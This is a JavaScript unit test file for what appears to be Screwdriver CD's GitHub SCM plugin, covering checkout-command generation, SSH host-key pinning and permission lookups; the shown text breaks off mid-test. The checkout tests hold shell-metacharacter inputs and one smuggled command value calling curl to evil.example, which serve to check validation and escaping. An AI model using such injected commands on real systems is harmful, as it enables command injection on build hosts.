/* eslint-disable max-lines-per-function */

'use strict';

const { assert, AssertionError } = require('chai');
const mockery = require('mockery');
const sinon = require('sinon');

const crypto = require('crypto');
const testPayloadClose = require('./data/github.pull_request.closed.json');
const testPayloadOpen = require('./data/github.pull_request.opened.json');
const testPayloadOpenFork = require('./data/github.pull_request.opened-fork.json');
const testPayloadPush = require('./data/github.push.json');
const testPayloadPushDeleted = require('./data/github.push.deleted.json');
const testPayloadPushTag = require('./data/github.push.tag.json');
const testPayloadRelease = require('./data/github.release.json');
const testPayloadReleaseBadAction = require('./data/github.release.badAction.json');
const testPayloadTag = require('./data/github.tag.json');
const testPayloadSync = require('./data/github.pull_request.synchronize.json');
const testPayloadBadAction = require('./data/github.pull_request.badAction.json');
const testPayloadPing = require('./data/github.ping.json');
const testPayloadPingBadSshHost = require('./data/github.ping.badSshHost.json');
const testWebhookConfigOpen = require('./data/webhookConfig.pull_request.opened.json');
const testWebhookConfigPushBadHead = require('./data/webhookConfig.push.badHead.json');
const testWebhookConfigPush = require('./data/webhookConfig.push.json');
const testCommands = require('./data/commands.json');
const testReadOnlyCommandsSsh = require('./data/readOnlyCommandsSsh.json');
const testReadOnlyCommandsHttps = require('./data/readOnlyCommandsHttps.json');
const testPrCommands = require('./data/prCommands.json');
const testForkPrCommands = require('./data/forkPrCommands.json');
const testCustomPrCommands = require('./data/customPrCommands.json');
const testRepoCommands = require('./data/repoCommands.json');
const testRootDirCommands = require('./data/rootDirCommands.json');
const testSpecialCharacterRootDirCommands = require('./data/specialCharacterRootDirCommands.json');
const testCommitBranchCommands = require('./data/commitBranchCommands.json');
const testChildCommands = require('./data/childCommands.json');
const testPrFiles = require('./data/github.pull_request.files.json');
const testPrGet = require('./data/github.pull_request.get.json');
const testPrGetNullMergeable = require('./data/github.pull_request.get.nullMergeable.json');
const testPrGetNoForkRepo = require('./data/github.pull_request.get.noForkRepo.json');
const testPrCreateComment = require('./data/github.pull_request.createComment.json');
const testPrListComment = require('./data/github.pull_request.listComment.json');
const testPrOpenedEnterpriseCloud = require('./data/github.pull_request.opened-cloud.json');

sinon.assert.expose(assert, {
    prefix: ''
});

describe('index', function () {
    // Time not important. Only life important
    this.timeout(5000);

    let GithubScm;
    let scm;
    let githubMock;
    let githubMockClass;
    let winstonMock;

    before(() => {
        mockery.enable({
            useCleanCache: true,
            warnOnUnregistered: false
        });
    });

    beforeEach(() => {
        githubMock = {
            issues: {
                createComment: sinon.stub(),
                updateComment: sinon.stub(),
                listComments: sinon.stub()
            },
            pulls: {
                create: sinon.stub(),
                get: sinon.stub(),
                list: sinon.stub()
            },
            repos: {
                createCommitStatus: sinon.stub(),
                createDeployKey: sinon.stub(),
                createOrUpdateFileContents: sinon.stub(),
                createWebhook: sinon.stub(),
                get: sinon.stub(),
                getBranch: sinon.stub(),
                getCommit: sinon.stub(),
                getCommitRefSha: sinon.stub(),
                getContent: sinon.stub(),
                listBranches: sinon.stub(),
                listWebhooks: sinon.stub(),
                updateWebhook: sinon.stub()
            },
            users: {
                getByUsername: sinon.stub()
            },
            orgs: {
                getMembershipForAuthenticatedUser: sinon.stub()
            },
            git: {
                createRef: sinon.stub(),
                getRef: sinon.stub(),
                getTag: sinon.stub()
            },
            paginate: sinon.stub(),
            request: sinon.stub()
        };
        githubMockClass = { Octokit: sinon.stub().returns(githubMock) };
        winstonMock = {
            info: sinon.stub(),
            warn: sinon.stub(),
            error: sinon.stub()
        };

        class GithubGqlMock {
            getEnterpriseUserAccount() {}
        }

        mockery.registerMock('@octokit/rest', githubMockClass);
        mockery.registerMock('screwdriver-logger', winstonMock);
        mockery.registerMock('screwdriver-scm-github-graphql', GithubGqlMock);

        // eslint-disable-next-line global-require
        GithubScm = require('..');

        scm = new GithubScm({
            fusebox: {
                retry: {
                    minTimeout: 1
                }
            },
            readOnly: {},
            oauthClientId: 'abcdefg',
            oauthClientSecret: 'hijklmno',
            secret: 'somesecret',
            commentUserToken: 'sometoken',
            gheHost: 'github.com'
        });
    });

    afterEach(() => {
        mockery.deregisterAll();
        mockery.resetCache();
    });

    after(() => {
        mockery.disable();
    });

    it('extends base class', () => {
        assert.isFunction(scm.getPermissions);
        assert.isFunction(scm.getCommitSha);
        assert.isFunction(scm.updateCommitStatus);
    });

    describe('constructor', () => {
        it('validates input', () => {
            try {
                scm = new GithubScm();
                assert.fail('should not get here');
            } catch (err) {
                assert.instanceOf(err, Error);
                assert.equal(err.name, 'ValidationError');
            }
        });

        it('accepts a well-formed sshHostKey array', () => {
            assert.doesNotThrow(() => {
                scm = new GithubScm({
                    oauthClientId: 'abcdefg',
                    oauthClientSecret: 'hijklmno',
                    secret: 'somesecret',
                    sshHostKey: ['github.com ssh-ed25519 AAAAKEY1', 'github.com ssh-rsa AAAAKEY2']
                });
            });
        });

        // Verbatim "Full Public Key Entries" from
        // https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/githubs-ssh-key-fingerprints
        // -- must be pastable into sshHostKey with zero editing.
        it("accepts GitHub's published SSH host key entries verbatim", () => {
            assert.doesNotThrow(() => {
                scm = new GithubScm({
                    oauthClientId: 'abcdefg',
                    oauthClientSecret: 'hijklmno',
                    secret: 'somesecret',
                    sshHostKey: [
                        'github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl',
                        'github.com ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBEmKSENjQEezOmxkZMy7opKgwFB9nkt5YRrYMjNuG5N87uRgg6CLrbo5wAdT/y6v0mKV0U2w0WZ2YB/++Tpockg=',
                        'github.com ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCj7ndNxQowgcQnjshcLrqPEiiphnt+VTTvDP6mHBL9j1aNUkY4Ue1gvwnGLVlOhGeYrnZaMgRK6+PKCUXaDbC7qtbW8gIkhL7aGCsOr/C56SJMy/BCZfxd1nWzAOxSDPgVsmerOBYfNqltV9/hWCqBywINIR+5dIg6JTJ72pcEpEjcYgXkE2YEFXV1JHnsKgbLWNlhScqb2UmyRkQyytRLtL+38TGxkxCflmO+5Z8CSSNY7GidjMIZ7Q4zMjA2n1nGrlTDkzwDCsw+wqFPGQA179cnfGWOWRVruj16z6XyvxvjJwbz0wQZ75XK5tKSb7FNyeIEs4TT4jk+S4dhPeAUC5y+bDYirYgM4GC7uEnztnZyaVWQ7B381AK4Qdrwt51ZqExKbQpTUNn+EjqoTwvqNj4kqx5QUCI0ThS/YkOxJCXmPUWZbhjpCg56i+2aB6CmK2JGhn57K5mj0MNdBXA4/WnwH6XoPWJzK5Nyu2zB3nAZp+S5hpQs+p1vN1/wsjk='
                    ]
                });
            });
        });

        it('rejects an sshHostKey entry missing the base64 key portion', () => {
            try {
                scm = new GithubScm({
                    oauthClientId: 'abcdefg',
                    oauthClientSecret: 'hijklmno',
                    secret: 'somesecret',
                    sshHostKey: ['ssh-ed25519-with-no-key-portion']
                });
                assert.fail('should not get here');
            } catch (err) {
                assert.instanceOf(err, Error);
                assert.equal(err.name, 'ValidationError');
            }
        });

        it('rejects a legacy two-token sshHostKey entry now that the host is required', () => {
            try {
                scm = new GithubScm({
                    oauthClientId: 'abcdefg',
                    oauthClientSecret: 'hijklmno',
                    secret: 'somesecret',
                    sshHostKey: ['ssh-ed25519 AAAAKEY1']
                });
                assert.fail('should not get here');
            } catch (err) {
                assert.instanceOf(err, Error);
                assert.equal(err.name, 'ValidationError');
            }
        });
    });

    describe('_githubCommand', () => {
        const config = {
            oauthClientId: 'abcdefg',
            oauthClientSecret: 'hijklmno',
            secret: 'somesecret'
        };
        const dummyOption = {
            action: 'get',
            token: 'sometoken'
        };

        it('can configure for Github Enterprise', () => {
            githubMock.repos.get.resolves({ data: {} });
            config.gheHost = 'github.screwdriver.cd';
            scm = new GithubScm(config);

            scm._githubCommand(dummyOption, () => {
                assert.equal(scm.octokitConfig.baseUrl, 'https://github.screwdriver.cd/api/v3');
                assert.calledWith(githubMockClass.Octokit, {
                    auth: 'token sometoken',
                    baseUrl: 'https://github.screwdriver.cd/api/v3'
                });
            });
        });

        it('runs octokit.request when scopeType is request', done => {
            githubMock.request.resolves({
                data: {},
                status: 200
            });
            dummyOption.scopeType = 'request';
            dummyOption.route = 'GET /dummy';
            dummyOption.params = { id: 1234 };
            scm = new GithubScm(config);

            scm._githubCommand(dummyOption, (err, response) => {
                if (err instanceof AssertionError) {
                    done(err);
                }
                assert.calledWith(githubMock.request, dummyOption.route, { id: dummyOption.params.id });
                assert.strictEqual(response.statusCode, 200);
                assert.isNull(err);
                done();
            });
        });

        it('fail octokit.request when scopeType is request', done => {
            githubMock.request.rejects({
                data: {},
                status: 500
            });
            dummyOption.scopeType = 'request';
            dummyOption.route = 'GET /dummy';
            dummyOption.params = {};
            scm = new GithubScm(config);

            scm._githubCommand(dummyOption, err => {
                try {
                    assert.strictEqual(err.statusCode, 500);
                    done();
                } catch (e) {
                    done(e);
                }
            });
        });

        it('runs octokit.issues when scopeType is issue', done => {
            githubMock.issues.createComment.resolves({
                data: {},
                status: 200
            });
            dummyOption.scopeType = 'issues';
            dummyOption.action = 'createComment';
            dummyOption.params = { issue_number: 1234 };
            scm = new GithubScm(config);

            scm._githubCommand(dummyOption, (err, response) => {
                if (err instanceof AssertionError) {
                    done(err);
                }
                assert.calledWith(githubMock.issues.createComment, { issue_number: dummyOption.params.issue_number });
                assert.strictEqual(response.statusCode, 200);
                assert.isNull(err);
                done();
            });
        });

        it('fail octokit.issues when scopeType is issue', done => {
            githubMock.issues.createComment.rejects({
                data: {},
                status: 500
            });
            dummyOption.scopeType = 'issues';
            dummyOption.action = 'createComment';
            dummyOption.params = {};
            scm = new GithubScm(config);

            scm._githubCommand(dummyOption, err => {
                try {
                    assert.strictEqual(err.statusCode, 500);
                    done();
                } catch (e) {
                    done(e);
                }
            });
        });
    });

    describe('getCheckoutCommand', () => {
        let config;
        const allowedBranchCategorySamples = [
            { category: 'ASCII digits', value: 'feature/20260615' },
            { category: 'ASCII uppercase', value: 'feature/RELEASE' },
            { category: 'ASCII lowercase', value: 'feature/release' },
            { category: 'hiragana', value: 'feature/ひらがなゔー' },
            { category: 'katakana', value: 'feature/カタカナヴー' },
            { category: 'cjk', value: 'feature/漢字東京' },
            { category: 'hangul', value: 'feature/한글테스트' },
            { category: 'greek', value: 'feature/alpha-β' },
            { category: 'jp punctuation', value: 'feature/、。々' },
            { category: 'jp brackets', value: 'feature/「名」【称】' },
            { category: 'fullwidth symbols', value: 'feature/（）：' },
            { category: 'fullwidth digits', value: 'feature/９８７' },
            { category: 'fullwidth letters', value: 'feature/Ｍｍ' }
        ];
        const rejectedBranchCategorySamples = [
            { category: 'ASCII symbols', value: 'feature/a+b.c=d,e@_](-)%' },
            { category: 'extended latin', value: 'feature/Angstrom-Ångström-Đ' },
            { category: 'control-special', value: 'feature/zero\u200bwidth※↑→−' },
            { category: 'circled numbers', value: 'feature/④⑥⑧' },
            { category: 'variation selector', value: 'feature/テスト\ufe0f' },
            { category: 'fullwidth symbols', value: 'feature/＃＆＞＿' }
        ];

        beforeEach(() => {
            config = {
                branch: 'branchName',
                host: 'github.com',
                org: 'screwdriver-cd',
                repo: 'guide',
                sha: '12345',
                prSource: 'branch',
                prBranchName: 'prBranchName'
            };
        });

        it('promises to get the checkout command for the pipeline branch', () =>
            scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testCommands);
            }));

        it('rejects branch names containing shell metacharacters', () => {
            config.branch = `'"\`;!#&$<>|`;

            return scm.getCheckoutCommand(config).then(
                () => assert.fail('expected getCheckoutCommand to reject'),
                err => {
                    assert.match(err.message, /Invalid branch name/);
                    assert.equal(err.statusCode, 400);
                }
            );
        });

        [`'`, '"', '`', ';', '!', '&', '$', '<', '>', '|'].forEach(char => {
            it(`rejects branch names containing shell metacharacter: ${char}`, () => {
                config.branch = `branch${char}name`;

                return scm.getCheckoutCommand(config).then(
                    () => assert.fail('expected getCheckoutCommand to reject'),
                    err => {
                        assert.match(err.message, /Invalid branch name/);
                        assert.equal(err.statusCode, 400);
                    }
                );
            });
        });

        it('accepts branch names with conservatively-safe special characters', () => {
            config.branch = 'feature/some_module.v1+rc1-final@host';

            return scm.getCheckoutCommand(config).then(command => {
                assert.isString(command.command);
                assert.isAbove(command.command.length, 0);
            });
        });

        it('rejects branch names containing unsupported unicode categories', () => {
            config.branch = 'feature/①②③※↑→−「」【】＆（）０１２３：＿ｍ./@+-()=,¥×Đα';

            return scm.getCheckoutCommand(config).then(
                () => assert.fail('expected getCheckoutCommand to reject'),
                err => {
                    assert.match(err.message, /Invalid branch name/);
                    assert.equal(err.statusCode, 400);
                }
            );
        });

        allowedBranchCategorySamples.forEach(sample => {
            it(`accepts branch names from category: ${sample.category}`, () => {
                config.branch = sample.value;

                return scm.getCheckoutCommand(config).then(command => {
                    assert.isString(command.command);
                    assert.isAbove(command.command.length, 0);
                });
            });
        });

        rejectedBranchCategorySamples.forEach(sample => {
            it(`rejects branch names from unsupported category: ${sample.category}`, () => {
                config.branch = sample.value;

                return scm.getCheckoutCommand(config).then(
                    () => assert.fail('expected getCheckoutCommand to reject'),
                    err => {
                        assert.match(err.message, /Invalid branch name/);
                        assert.equal(err.statusCode, 400);
                    }
                );
            });
        });

        ['🚗', ':', '[', '\\'].forEach(char => {
            it(`rejects branch names containing unsupported character: ${char}`, () => {
                config.branch = `branch${char}name`;

                return scm.getCheckoutCommand(config).then(
                    () => assert.fail('expected getCheckoutCommand to reject'),
                    err => {
                        assert.match(err.message, /Invalid branch name/);
                        assert.equal(err.statusCode, 400);
                    }
                );
            });
        });

        it('does not pin the host key or touch known_hosts when sshHostKey is not configured', () =>
            scm.getCheckoutCommand(config).then(command => {
                const configMatch = command.command.match(/"([^"]+)"\s*\|\s*base64 -d >> ~\/\.ssh\/config/);

                assert.isOk(configMatch, 'expected an ~/.ssh/config printf step');
                assert.include(Buffer.from(configMatch[1], 'base64').toString(), 'StrictHostKeyChecking accept-new');
                assert.notInclude(command.command, 'known_hosts');
            }));

        it('pins the host key and seeds known_hosts when sshHostKey is configured', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                sshHostKey: ['github.com ssh-ed25519 AAAAKEY1', 'github.com ssh-rsa AAAAKEY2']
            });

            return scm.getCheckoutCommand(config).then(command => {
                const configMatch = command.command.match(/"([^"]+)"\s*\|\s*base64 -d >> ~\/\.ssh\/config/);
                const knownHostsMatch = command.command.match(/"([^"]+)"\s*\|\s*base64 -d >> ~\/\.ssh\/known_hosts/);

                assert.isOk(configMatch, 'expected an ~/.ssh/config printf step');
                assert.isOk(knownHostsMatch, 'expected an ~/.ssh/known_hosts printf step');

                const decodedConfig = Buffer.from(configMatch[1], 'base64').toString();
                const decodedKnownHosts = Buffer.from(knownHostsMatch[1], 'base64').toString();

                assert.include(decodedConfig, 'StrictHostKeyChecking yes');
                assert.strictEqual(decodedKnownHosts, 'github.com ssh-ed25519 AAAAKEY1\ngithub.com ssh-rsa AAAAKEY2\n');
            });
        });

        it('gets the checkout command with https clone type when read-only is enabled', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheHost: 'github.screwdriver.cd',
                secret: 'somesecret',
                readOnly: {
                    enabled: true,
                    cloneType: 'https'
                }
            });

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testReadOnlyCommandsHttps);
            });
        });

        it('gets the checkout command with ssh clone type when read-only is enabled', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheHost: 'github.screwdriver.cd',
                secret: 'somesecret',
                readOnly: {
                    enabled: true,
                    cloneType: 'ssh'
                }
            });

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testReadOnlyCommandsSsh);
            });
        });

        it('promises to get the checkout command for a pull request', () => {
            config.prRef = 'pull/3/merge';

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testPrCommands);
            });
        });

        it('rejects PR branch names containing shell metacharacters', () => {
            config.prRef = 'pull/3/merge';
            config.prBranchName = `'"\`;!#&$<>|`;

            return scm.getCheckoutCommand(config).then(
                () => assert.fail('expected getCheckoutCommand to reject'),
                err => {
                    assert.match(err.message, /Invalid PR branch name/);
                    assert.equal(err.statusCode, 400);
                }
            );
        });

        [`'`, '"', '`', ';', '!', '&', '$', '<', '>', '|'].forEach(char => {
            it(`rejects PR branch names containing shell metacharacter: ${char}`, () => {
                config.prRef = 'pull/3/merge';
                config.prBranchName = `branch${char}name`;

                return scm.getCheckoutCommand(config).then(
                    () => assert.fail('expected getCheckoutCommand to reject'),
                    err => {
                        assert.match(err.message, /Invalid PR branch name/);
                        assert.equal(err.statusCode, 400);
                    }
                );
            });
        });

        it('rejects PR branch names containing unsupported unicode categories', () => {
            config.prRef = 'pull/3/merge';
            config.prBranchName = 'pr/①②③※↑→−「」【】＆（）０１２３：＿ｍ./@+-()=,¥×Đα';

            return scm.getCheckoutCommand(config).then(
                () => assert.fail('expected getCheckoutCommand to reject'),
                err => {
                    assert.match(err.message, /Invalid PR branch name/);
                    assert.equal(err.statusCode, 400);
                }
            );
        });

        it('promises to get the checkout command for a pull request from forked repo', () => {
            config.prRef = 'pull/3/merge';
            config.prSource = 'fork';

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testForkPrCommands);
            });
        });

        it('promises to get the checkout command with custom username and email', () => {
            config.prRef = 'pull/3/merge';

            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                username: 'pqrs',
                email: 'dev-null@my.email.com'
            });

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testCustomPrCommands);
            });
        });

        it('promises to get the checkout command for a repo manifest file', () => {
            config.manifest = 'git@github.com:org/repo.git/default.xml';

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testRepoCommands);
            });
        });

        it('escapes shell metacharacters in the repo manifest value', () => {
            config.manifest = `x'; curl http://evil.example/pwn; echo 'x`;

            return scm.getCheckoutCommand(config).then(command => {
                assert.include(
                    command.command,
                    `sd-repo -manifestUrl='x'"'"'; curl http://evil.example/pwn; echo '"'"'x' -sourceRepo=`
                );
            });
        });

        it('promises to get the checkout command when rootDir is passed in', () => {
            config.rootDir = 'src/app/component';

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testRootDirCommands);
            });
        });

        it('promises to get the checkout command when rootDir with special characters is passed in', () => {
            config.rootDir = '!"#$%&\'()-=|@`{:;+]},<.>　🚗';

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testSpecialCharacterRootDirCommands);
            });
        });

        it('quotes rootDir containing parentheses for shell commands', () => {
            config.rootDir = 'src/app/(component)';

            return scm.getCheckoutCommand(config).then(command => {
                assert.include(command.command, "mkdir -p 'src/app/(component)'");
                assert.include(command.command, "cd 'src/app/(component)'");
            });
        });

        it('promises to use committed branch', () => {
            config.commitBranch = 'commitBranch';

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testCommitBranchCommands);
            });
        });

        it('promises to get the checkout command for a child pipeline', () => {
            config.parentConfig = {
                branch: 'master',
                host: 'github.com',
                org: 'screwdriver-cd',
                repo: 'parent-to-guide',
                sha: '54321'
            };

            return scm.getCheckoutCommand(config).then(command => {
                assert.deepEqual(command, testChildCommands);
            });
        });

        it('rejects parent branch names containing unsupported unicode categories', () => {
            config.parentConfig = {
                branch: 'feature/①②③※↑→−「」【】＆（）０１２３：＿ｍ./@+-()=,¥×Đα',
                host: 'github.com',
                org: 'screwdriver-cd',
                repo: 'parent-to-guide',
                sha: '54321'
            };

            return scm.getCheckoutCommand(config).then(
                () => assert.fail('expected getCheckoutCommand to reject'),
                err => {
                    assert.match(err.message, /Invalid parent branch name/);
                    assert.equal(err.statusCode, 400);
                }
            );
        });
    });

    describe('getCommitSha', () => {
        const scmUri = 'github.com:920414:master';
        const branch = {
            commit: {
                sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e'
            }
        };
        const config = {
            scmUri,
            token: 'somerandomtoken'
        };

        it('promises to get the commit sha without prNum', () => {
            githubMock.repos.getBranch.resolves({ data: branch });
            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });

            return scm.getCommitSha(config).then(data => {
                assert.deepEqual(data, branch.commit.sha);
                assert.calledWith(githubMock.repos.getBranch, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    branch: 'master'
                });
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '920414' });
            });
        });

        it('promises to get the commit sha without prNum when scmRepo is passed', () => {
            const configWithScmRepo = { ...config };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/screwdriver-cd/models/tree/branch',
                name: 'screwdriver-cd/models'
            };

            githubMock.repos.getBranch.resolves({ data: branch });
            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });

            return scm.getCommitSha(configWithScmRepo).then(data => {
                assert.notCalled(githubMock.request);
                assert.deepEqual(data, branch.commit.sha);
                assert.calledWith(githubMock.repos.getBranch, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    branch: 'master'
                });
            });
        });

        it('promises to get the commit sha with prNum', () => {
            config.prNum = 1;
            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm.getCommitSha(config).then(data => {
                assert.deepEqual(data, branch.commit.sha);
                assert.calledWith(githubMock.pulls.get, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    pull_number: config.prNum
                });
                delete config.prNum;
            });
        });

        it('fails when unable to get a repo by ID', () => {
            const error = new Error('githubBreaking');

            githubMock.request.rejects(error);

            return scm
                .getCommitSha(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(err => {
                    assert.deepEqual(err, error);

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '920414' });
                });
        });

        it('fails when unable to get the branch info from a repo', () => {
            const error = new Error('githubBreaking');

            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });
            githubMock.repos.getBranch.rejects(error);

            return scm
                .getCommitSha(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(err => {
                    assert.deepEqual(err, error);

                    assert.calledWith(githubMock.repos.getBranch, {
                        owner: 'screwdriver-cd',
                        repo: 'models',
                        branch: 'master'
                    });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '920414' });
                });
        });
    });

    describe('getCommitRefSha', () => {
        const config = {
            token: 'somerandomtoken',
            owner: 'screwdriver-cd',
            repo: 'models',
            refType: 'tags',
            ref: 'v0.0.1'
        };
        const sha = '6dcb09b5b57875f334f61aebed695e2e4193db5e';
        const tagSha = '4f221012e995621480aa8c4b2f503c23b1a075b2';

        it('promises to get the commit sha', () => {
            githubMock.git.getRef.resolves({ data: { object: { sha, type: 'commit' } } });

            return scm.getCommitRefSha(config).then(data => {
                assert.deepEqual(data, sha);

                assert.calledWith(githubMock.git.getRef, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    ref: 'tags/v0.0.1'
                });
            });
        });

        it('promises to get the commit sha for tag', () => {
            githubMock.git.getRef.resolves({ data: { object: { sha: tagSha, type: 'tag' } } });
            githubMock.git.getTag.resolves({ data: { object: { sha } } });

            return scm.getCommitRefSha(config).then(data => {
                assert.deepEqual(data, sha);

                assert.calledWith(githubMock.git.getRef, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    ref: 'tags/v0.0.1'
                });
                assert.calledWith(githubMock.git.getTag, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    tag_sha: tagSha
                });
            });
        });

        it('throws error when getRef API returned unexpected type', () => {
            const type = Math.random().toString(36).slice(-8);
            const err = `Cannot handle ${type} type`;

            githubMock.git.getRef.resolves({ data: { object: { sha: tagSha, type } } });
            githubMock.git.getTag.resolves({ data: { object: { sha } } });

            return scm
                .getCommitRefSha(config)
                .then(() => assert.fail('This should not fail the test'))
                .catch(actual => {
                    assert.deepEqual(actual.message, err);
                    assert.strictEqual(actual.statusCode, 500);
                });
        });

        it('throws error when failed to get the commit sha', () => {
            const err = new Error('githubError');

            githubMock.git.getRef.rejects(err);

            return scm.getCommitRefSha(config).catch(actual => {
                assert.deepEqual(actual, err);
            });
        });
    });

    describe('getPermissions', () => {
        const scmUri = 'github.com:359478:master';
        const repo = {
            permissions: {
                admin: true,
                push: false,
                pull: false
            },
            archived: false
        };
        const config = {
            scmUri,
            token: 'somerandomtoken'
        };

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });
        });

        it('promises to get permissions', () => {
            githubMock.repos.get.resolves({ data: repo });

            return scm.getPermissions(config).then(data => {
                assert.deepEqual(data, { ...repo.permissions, archived: repo.archived });

                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '359478' });

                assert.calledWith(githubMock.repos.get, {
                    owner: 'screwdriver-cd',
                    repo: 'models'
                });
            });
        });

        it('promises to get permissions without querying github when scmRepo is passed', () => {
            const configWithScmRepo = { ...config };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/screwdriver-cd/models/tree/branch',
                name: 'screwdriver-cd/models'
            };

            githubMock.repos.get.resolves({ data: repo });

            return scm.getPermissions(configWithScmRepo).then(data => {
                assert.deepEqual(data, { ...repo.permissions, archived: repo.archived });

                assert.notCalled(githubMock.request);

                assert.calledWith(githubMock.repos.get, {
                    owner: 'screwdriver-cd',
                    repo: 'models'
                });
            });
        });

        it('returns an error when github command fails', () => {
            const err = new Error('githubError');

            githubMock.repos.get.rejects(err);

            return scm
                .getPermissions(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(error => {
                    assert.deepEqual(error, err);

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '359478' });
                });
        });

        it('catches and discards Github errors when it has a suspended user error message', () => {
            const err = new Error('Sorry. Your account was suspended.');

            // in the lookupScmUri()
            githubMock.request.rejects(err);

            return scm
                .getPermissions(config)
                .then(result => {
                    assert.deepEqual(result, { admin: false, push: false, pull: false });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '359478' });

                    assert.notCalled(githubMock.repos.get);

                    assert.calledWith(
                        winstonMock.info,
                        "User's account suspended for github.com:359478:master, " +
                            'it will be removed from pipeline admins.'
                    );
                })
                .catch(() => {
                    assert(false, 'Error should be handled if error message has "suspend" string');
                });
        });
    });

    describe('getOrgPermissions', () => {
        const permission = {
            role: 'admin',
            state: 'active'
        };
        const result = {
            admin: true,
            member: false
        };
        const config = {
            organization: 'screwdriver-cd',
            username: 'foo',
            token: 'somerandomtoken'
        };

        beforeEach(() => {
            githubMock.orgs.getMembershipForAuthenticatedUser.resolves({ data: permission });
        });

        it('promises to get organization permissions', () => {
            githubMock.orgs.getMembershipForAuthenticatedUser.resolves({ data: permission });

            return scm.getOrgPermissions(config).then(data => {
                assert.deepEqual(data, result);
                assert.calledWith(githubMock.orgs.getMembershipForAuthenticatedUser, {
                    org: config.organization
                });
            });
        });

        it('promises to get organization permissions when state is not active', () => {
            permission.state = 'inactive';
            result.admin = false;
            githubMock.orgs.getMembershipForAuthenticatedUser.resolves({ data: permission });

            return scm.getOrgPermissions(config).then(data => {
                assert.deepEqual(data, result);
                assert.calledWith(githubMock.orgs.getMembershipForAuthenticatedUser, {
                    org: config.organization
                });
            });
        });

        it('returns an error when github command fails', () => {
            const err = new Error('githubError');

            githubMock.orgs.getMembershipForAuthenticatedUser.rejects(err);

            return scm
                .getOrgPermissions(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(error => {
                    assert.deepEqual(error, err);
                    assert.calledWith(githubMock.orgs.getMembershipForAuthenticatedUser, {
                        org: config.organization
                    });
                });
        });
    });

    describe('lookupScmUri', () => {
        const scmUri = 'github.com:23498:targetBranch';

        it('looks up a repo by SCM URI', () => {
            const testResponse = {
                full_name: 'screwdriver-cd/models',
                private: false
            };

            githubMock.request.resolves({ data: testResponse });

            return scm
                .lookupScmUri({
                    scmUri,
                    token: 'sometoken'
                })
                .then(repoData => {
                    assert.deepEqual(repoData, {
                        branch: 'targetBranch',
                        host: 'github.com',
                        repo: 'models',
                        owner: 'screwdriver-cd',
                        rootDir: '',
                        privateRepo: false
                    });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '23498' });
                });
        });

        it('looks up a repo by github.com as default for open source using', () => {
            const testResponse = {
                full_name: 'screwdriver-cd/models',
                private: false
            };

            githubMock.request.resolves({ data: testResponse });

            scm = new GithubScm({
                fusebox: {
                    retry: {
                        minTimeout: 1
                    }
                },
                readOnly: {},
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                commentUserToken: 'sometoken',
                gheHost: undefined
            });

            return scm
                .lookupScmUri({
                    scmUri,
                    token: 'sometoken'
                })
                .then(repoData => {
                    assert.deepEqual(repoData, {
                        branch: 'targetBranch',
                        host: 'github.com',
                        repo: 'models',
                        owner: 'screwdriver-cd',
                        rootDir: '',
                        privateRepo: false
                    });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '23498' });
                });
        });

        it('looks up a repo by SCM URI with rootDir', () => {
            const testResponse = {
                full_name: 'screwdriver-cd/models',
                private: false
            };

            githubMock.request.resolves({ data: testResponse });

            return scm
                .lookupScmUri({
